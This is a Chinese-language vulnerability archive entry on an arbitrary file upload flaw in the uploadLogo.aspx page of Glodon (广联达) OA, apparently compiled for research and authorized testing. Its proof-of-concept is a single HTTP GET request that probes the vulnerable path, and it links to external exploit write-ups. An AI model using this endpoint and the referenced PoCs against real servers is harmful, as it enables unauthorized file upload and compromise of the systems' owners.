---
title: 广联达OA uploadLogo.aspx 任意文件上传漏洞
cve: ''
severity: 严重
type: 文件上传
vendor: 广联达
product: 广联达OA
published: '2024-04-07'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/675764c5-ebad-4d71-bd17-7ee6427aa1a8
biupoc_url: https://poc.biu.life/ti/2zv3jCT1V2CIar8V7xPjUXUb93T_FTTM6mSzWX0xfcC0x0Ss4DCsz1gT-GzTW6Odgmibi_UCzYzLTzP-QMXBMPzwLZHSuyOf1nxwZbFIjA
references:
- https://github.com/Sec-Fork/POC-20241008/blob/main/%E8%81%94%E8%BE%BEOA/%E8%81%94%E8%BE%BEOA%20uploadLogo.aspx%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0.md
- https://cn-sec.com/archives/2185688.html
- https://blog.csdn.net/qq_44905116/article/details/137102773
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E8%81%94%E8%BE%BEOA/%E8%81%94%E8%BE%BEOA%E6%8E%A5%E5%8F%A3uploadImg.aspx%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://github.com/Nriver/wy876-POC
- https://www.jiwo.org/ken/detail.php?id=3330
- https://cn-sec.com/archives/2622379.html
- https://github.com/adysec/POC/blob/main/wpoc/%E5%B9%BF%E8%81%94%E8%BE%BEOA/%E5%B9%BF%E8%81%94%E8%BE%BEOA%E5%89%8D%E5%8F%B0%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0.md
- https://www.ddpoc.com/DVB-2023-4256.html
- https://zhuanlan.zhihu.com/p/1932214870562047555
---

# 广联达OA uploadLogo.aspx 任意文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/2zv3jCT1V2CIar8V7xPjUXUb93T_FTTM6mSzWX0xfcC0x0Ss4DCsz1gT-GzTW6Odgmibi_UCzYzLTzP-QMXBMPzwLZHSuyOf1nxwZbFIjA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：文件上传
- **影响产品**：广联达OA
- **收录日期**：2024-04-07
- **PoC 状态**：Public

## 描述

广联达OA uploadLogo.aspx 任意文件上传漏洞

## PoC

```http
GET /Hosp_Portal/uploadLogo.aspx HTTP/1.1
Host: 
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Accept-Encoding: gzip, deflate, br
Accept-Language: en-US,en;q=0.9
Connection: keep-alive
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/[REDACTED] Safari/537.36
```

独立文件：[`pocs/2024/2024_广联达oa-uploadlogo-aspx-任意文件上传漏洞.http`](../../pocs/2024/2024_广联达oa-uploadlogo-aspx-任意文件上传漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/675764c5-ebad-4d71-bd17-7ee6427aa1a8
- https://github.com/Sec-Fork/POC-20241008/blob/main/%E8%81%94%E8%BE%BEOA/%E8%81%94%E8%BE%BEOA%20uploadLogo.aspx%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0.md
- https://cn-sec.com/archives/2185688.html
- https://blog.csdn.net/qq_44905116/article/details/137102773
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E8%81%94%E8%BE%BEOA/%E8%81%94%E8%BE%BEOA%E6%8E%A5%E5%8F%A3uploadImg.aspx%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://github.com/Nriver/wy876-POC
- https://www.jiwo.org/ken/detail.php?id=3330
- https://cn-sec.com/archives/2622379.html
- https://github.com/adysec/POC/blob/main/wpoc/%E5%B9%BF%E8%81%94%E8%BE%BEOA/%E5%B9%BF%E8%81%94%E8%BE%BEOA%E5%89%8D%E5%8F%B0%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0.md
- https://www.ddpoc.com/DVB-2023-4256.html
- https://zhuanlan.zhihu.com/p/1932214870562047555
